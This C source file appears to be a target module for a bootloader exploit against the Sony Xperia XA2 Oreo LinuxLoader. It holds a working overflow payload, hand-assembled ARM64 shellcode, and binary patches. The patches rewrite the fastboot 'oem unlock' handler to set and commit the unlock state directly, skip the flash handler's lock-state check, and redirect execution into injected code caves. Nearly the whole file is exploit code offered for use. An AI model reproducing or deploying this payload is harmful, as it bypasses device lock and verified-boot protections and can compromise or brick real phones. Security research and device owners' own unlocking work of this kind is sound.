// SPDX-License-Identifier: GPL-3.0-or-later
/*
 * target-xa2o.c - Xperia XA2 (SDM630) Oreo X_Boot_SDM630_LA1.0_O_123 target
 *
 * LinuxLoader PE: work/newdev/xa2_oreo/LinuxLoader.pe
 * SHA-256 9f11569778a1fd7531ab457abae69c8e7eb07495f3246cea6be18eafd8a5b8c1
 *
 * Hardware measurement (H3123, unlocked): D = LinuxLoader - USB buffer =
 * 0x100000, deterministic across boots (Oreo bootloader LA1.0_O_123).
 */

#define XA2O_OPW(ptr, w) \
    OPCODE(ptr, (w) & 0xff, ((w) >> 8) & 0xff, \
               ((w) >> 16) & 0xff, ((w) >> 24) & 0xff)

static const int xa2o_offset = 0x0058;
static const int xa2o_size   = 0x106000;
static const int xa2o_unlocked_size = 0;

static const int64_t xa2o_test3_hitadj  = -4;
static const int64_t xa2o_test3_baseadj = 0;
static const int xa2o_stage1_cont = 0x2323c;
static const char xa2o_test4_cmd[] = "flash:fb";


static void xa2o_setup_test2(unsigned char *buff, int size, int offset)
{
    (void)buff; (void)size; (void)offset;
}

/* test3 distance probe (kept for later firmware variant checks). */
static void xa2o_setup_test3(unsigned char *buff, int size, int offset)
{
    static const uint32_t strlen_stub[] = {
        0xaa0003e1, 0x39400022, 0x34000062, 0x91000421,
        0x17fffffd, 0xcb000020, 0xd65f03c0,
    };
    static const uint32_t strncmp_stub[] = {
        0xb4000142, 0x39400003, 0x39400024, 0x6b04007f,
        0x54000101, 0x340000a3, 0x91000400, 0x91000421,
        0xd1000442, 0x17fffff7, 0x52800000, 0xd65f03c0,
        0x4b040060, 0xd65f03c0,
    };
    int i, j;

    memset(buff, 0, size);
    if (offset < 0)
        offset = xa2o_offset;
    offset += (0x20 - offset) & 0xff;

    for (i = offset; i < size; i += 0x100) {
        unsigned char *b = buff + i;
        int p = 0x2000 + i / 0x100 * 16;

        for (j = 0; j < 0x100; j += 4)
            XA2O_OPW(b + j, 0xd65f03c0);  // ret

        XA2O_OPW(b + 0x00, 0x10000003);   // adr    x3, #0 (block start)
        XA2O_OPW(b + 0x04, 0x53002fcb);   // ubfx   w11, w30, #0, #12
        XA2O_OPW(b + 0x08, 0x7108f17f);   // cmp    w11, #0x23c
        XA2O_OPW(b + 0x0c, 0x54000181);   // b.ne   #0x30 (to 0x3c)
        XA2O_OPW(b + 0x10, 0xd2890405);   // movz   x5, #0x4820
        XA2O_OPW(b + 0x14, 0xcb050064);   // sub    x4, x3, x5  (LL base)
        XA2O_OPW(b + 0x18, 0xb9404061);   // ldr    w1, [x3, #0x40]
        XA2O_OPW(b + 0x1c, 0xcb010060);   // sub    x0, x3, x1
        XA2O_OPW(b + 0x20, 0xf800701e);   // stur   x30, [x0, #7]
        XA2O_OPW(b + 0x24, 0xf800f004);   // stur   x4, [x0, #0xf]
        XA2O_OPW(b + 0x28, 0xaa0003e1);   // mov    x1, x0
        XA2O_OPW(b + 0x2c, 0xf0000520);   // adrp   x0, #0xab000
        XA2O_OPW(b + 0x30, 0x912a0000);   // add    x0, x0, #0xa80
        XA2O_OPW(b + 0x34, 0x94006772);   // bl     0x1e61c (fail wrapper)
        XA2O_OPW(b + 0x38, 0x14007ad7);   // b      0x233b4 (epilogue)
        // 0x3c ret
        *(uint32_t *)(b + 0x40) = i - p;

        for (j = 0; j < (int)(sizeof(strlen_stub) / sizeof(strlen_stub[0])); j++)
            *(uint32_t *)(b + 0x64 + 4 * j) = strlen_stub[j];

        for (j = 0; j < (int)(sizeof(strncmp_stub) / sizeof(strncmp_stub[0])); j++)
            *(uint32_t *)(b + 0x84 + 4 * j) = strncmp_stub[j];

        *(uint32_t *)(b + 0xdc) = 0x17ffffea;   // b 0x84

        snprintf((char *)buff + p, 8, "%06x:", i & 0xffffff);
    }
}

static const int xa2o_ll_offset = 0x100000;

/*
 * First-phase overflow payload shared by test4/test5.
 * Copies the original low LinuxLoader PE bytes to offset 0x100000 and
 * patches only the download-size helper at RVA 0x4820.
 */
static void xa2o_setup_firstphase(unsigned char *buff, int size, int payloadsize, uint32_t addend)
{
    int i;
    unsigned char orig[0x6000];
    static const uint32_t handler_tpl[] = {
        0x53002fcb,  // ubfx   w11, w30, #0, #12
        0x5280478c,  // mov    w12, #0x23c
        0x6b0c017f,  // cmp    w11, w12
        0x540001c1,  // b.ne   #0x38 (ret)
        0xd286478b,  // mov    x11, #0x323c
        0xf2a0004b,  // movk   x11, #2, lsl #16
        0xcb0b03ce,  // sub    x14, x30, x11
        0x9000074d,  // adrp   x13, #0xec000
        0x9132c1ad,  // add    x13, x13, #0xcb0
        0xf94001ac,  // ldr    x12, [x13]
        0xf90001ae,  // str    x14, [x13]
        0x00000000,  // mov    w15, #addend lo
        0x00000000,  // movk   w15, #addend hi, lsl 16
        0x8b0f01cf,  // add    x15, x14, x15
        0xa900326f,  // stp    x15, x12, [x19]
        0x18000060,  // ldr    w0, literal
        0xd65f03c0,  // ret
        0xd65f03c0,  // ret (mismatch)
        0x00000000,  // literal payloadsize
    };
    uint32_t handler[sizeof(handler_tpl) / sizeof(handler_tpl[0])];

    if (size < xa2o_ll_offset)
        return;

    int copylen = (int)sizeof(orig);
    if (xa2o_ll_offset + copylen > size)
        copylen = size - xa2o_ll_offset;

    memcpy(orig, buff, copylen);
    memset(buff, 0, xa2o_ll_offset);
    memcpy(buff + xa2o_ll_offset, orig, copylen);
    if (size > xa2o_ll_offset + copylen)
        memset(buff + xa2o_ll_offset + copylen, 0,
               size - xa2o_ll_offset - copylen);

    int pos = xa2o_ll_offset + 0x4820;
    if (pos + (int)sizeof(handler) > size)
        return;

    memcpy(handler, handler_tpl, sizeof(handler));
    handler[11] = 0x5280000f | ((addend & 0xffff) << 5);
    handler[12] = 0x72a0000f | (((addend >> 16) & 0xffff) << 5);

    for (i = 0; i < (int)(sizeof(handler) / sizeof(handler[0])); i++)
        XA2O_OPW(buff + pos + 4 * i, handler[i]);
    *(uint32_t *)(buff + pos + 0x48) = payloadsize;
}

static void xa2o_setup_test4(unsigned char *buff, int size, int offset,
                             int payloadsize)
{
    (void)offset;
    xa2o_setup_firstphase(buff, size, payloadsize, 0x11111111);
}

static void xa2o_setup_test5(unsigned char *buff, int size, int offset,
                             int payloadsize)
{
    (void)offset;
    xa2o_setup_firstphase(buff, size, payloadsize, 0x2323c);
}

static void xa2o_patch_abl(unsigned char *ablcode, int extended)
{
    (void)extended;
    int k;

    // Patch the "oem unlock" fastboot handler (entry 0x469c4, x19 = " Y"/" X" arg).
    // Directly set the bootloader unlock state byte (0xec1e0+0xd) from 'X'/'Y'
    // ('X' = 0 locked, 'Y' = 1 unlocked) and commit it to RPMB/TA.  Other
    // arguments keep the original validation path.
    XA2O_OPW(ablcode + 0x469fc, 0x39400662);                 // ldrb  w2, [x19, #1]
    XA2O_OPW(ablcode + 0x46a00, 0x51016042);                 // sub   w2, w2, #0x58
    XA2O_OPW(ablcode + 0x46a04, 0x7100045f);                 // cmp   w2, #0x01
    XA2O_OPW(ablcode + 0x46a08, 0x54000248);                 // b.hi  0x46a50
    XA2O_OPW(ablcode + 0x46a0c, 0xd0000521);                 // adrp  x1, #0xec000
    XA2O_OPW(ablcode + 0x46a10, 0x91078021);                 // add   x1, x1, #0x1e0
    XA2O_OPW(ablcode + 0x46a14, 0x39003422);                 // strb  w2, [x1, #0xd]
    XA2O_OPW(ablcode + 0x46a18, 0x52813302);                 // mov   w2, #0x998
    XA2O_OPW(ablcode + 0x46a1c, 0x52800020);                 // mov   w0, #0x01
    XA2O_OPW(ablcode + 0x46a20, 0x97ff2a38);                 // bl    0x11300 (commit)
    XA2O_OPW(ablcode + 0x46a24, 0x14000008);                 // b     0x46a44
    XA2O_OPW(ablcode + 0x46a4c, 0x14000050);                 // "Device already unlocked": b 0x46b8c (OKAY response)

    // Skip lock-state check in flash handler
    XA2O_OPW(ablcode + 0x21e38, 0xd503201f);                 // nop

    // "Download Finished" final path -> code cave cache maintenance.
    // The download completion callback runs repeatedly while the payload is
    // still arriving, so cache lines on the common path are already fetched
    // with stale code by the time the last chunk lands.  Hook the final-only
    // success branch at 0x20b48 (far from the partial chunks path) and flush
    // the whole downloaded image there before returning to the command loop.
    static const uint32_t cache_cave[] = {
        0xf94022c0,  // ldr    x0, [x22, #0x40]      (buffer / LL base)
        0xf94012c1,  // ldr    x1, [x22, #0x20]      (size)
        0x8b010001,  // add    x1, x0, x1            (end)
        0xd50b7e20,  // dc     civac, x0
        0x91010000,  // add    x0, x0, #0x40         (next cache line)
        0xeb01001f,  // cmp    x0, x1
        0x54ffffab,  // b.lt   #-0xc
        0xd5033f9f,  // dsb    sy
        0xd508751f,  // ic     iallu
        0xd5033fdf,  // isb
        0xb7f80053,  // tbnz   x19, #0x3f, #0xdf630 (error path)
        0x17fd0598,  // b      #0x20c8c             (success epilogue)
        0x17fd0547,  // b      #0x20b4c             (error path)
    };
    for (k = 0; k < (int)(sizeof(cache_cave) / sizeof(cache_cave[0])); k++)
        XA2O_OPW(ablcode + 0xdf600 + 4 * k, cache_cave[k]);
    XA2O_OPW(ablcode + 0x20b48, 0x1402faae);                 // b 0xdf600

    // "No such partition." path of flash handler -> second phase shellcode
    XA2O_OPW(ablcode + 0x21e80, 0x1402f56e);                 // b 0xdf438

    static const uint32_t sc[] = {
        0xb0fff903,  // adrp   x3, #0 (LL base)
        0xd1001aa4,  // sub    x4, x21, #6 (USB buffer base)
        0x9100c3e0,  // add    x0, sp, #0x30
        0x52800106,  // mov    w6, #8
        0x531c7c67,  // lsr    w7, w3, #0x1c
        0x710024ff,  // cmp    w7, #9
        0x1100c0e8,  // add    w8, w7, #0x30
        0x11015ce9,  // add    w9, w7, #0x57
        0x1a899107,  // csel   w7, w8, w9, ls
        0x39000007,  // strb   w7, [x0]
        0x91000400,  // add    x0, x0, #1
        0x531c6c63,  // lsl    w3, w3, #4
        0x710004c6,  // subs   w6, w6, #1
        0x54fffee1,  // b.ne   -0x24
        0x528005e7,  // mov    w7, #0x2f ('/')
        0x39000007,  // strb   w7, [x0]
        0x91000400,  // add    x0, x0, #1
        0x52800106,  // mov    w6, #8
        0x531c7c87,  // lsr    w7, w4, #0x1c
        0x710024ff,  // cmp    w7, #9
        0x1100c0e8,  // add    w8, w7, #0x30
        0x11015ce9,  // add    w9, w7, #0x57
        0x1a899107,  // csel   w7, w8, w9, ls
        0x39000007,  // strb   w7, [x0]
        0x91000400,  // add    x0, x0, #1
        0x531c6c84,  // lsl    w4, w4, #4
        0x710004c6,  // subs   w6, w6, #1
        0x54fffee1,  // b.ne   -0x24
        0x52800147,  // mov    w7, #0x0a ('\n')
        0x39000007,  // strb   w7, [x0]
        0x91000400,  // add    x0, x0, #1
        0x3900001f,  // strb   wzr, [x0]
        0x9100c3e1,  // add    x1, sp, #0x30
        0x90fffe60,  // adrp   x0, #0xab000
        0x912a0000,  // add    x0, x0, #0xa80
        0x97fcfc56,  // bl     #0x1e61c (fail wrapper)
        0x17fd0bed,  // b      #0x2247c (handler epilogue)
    };
    for (k = 0; k < (int)(sizeof(sc) / sizeof(sc[0])); k++)
        XA2O_OPW(ablcode + 0xdf438 + 4 * k, sc[k]);
}

static const int xa2o_vb_size = 0xc000;

static void xa2o_test6_patch(unsigned char *vbcode, int size, int offset)
{
    (void)vbcode; (void)size; (void)offset;
}

static void xa2o_test7_patch(unsigned char *ablcode, int size, int offset)
{
    (void)ablcode; (void)size; (void)offset;
}

static void xa2o_test8_patch(unsigned char *ablcode, int size, int offset)
{
    (void)ablcode; (void)size; (void)offset;
}

static void xa2o_test9_patch(unsigned char *vbcode, int size, int offset)
{
    (void)vbcode; (void)size; (void)offset;
}
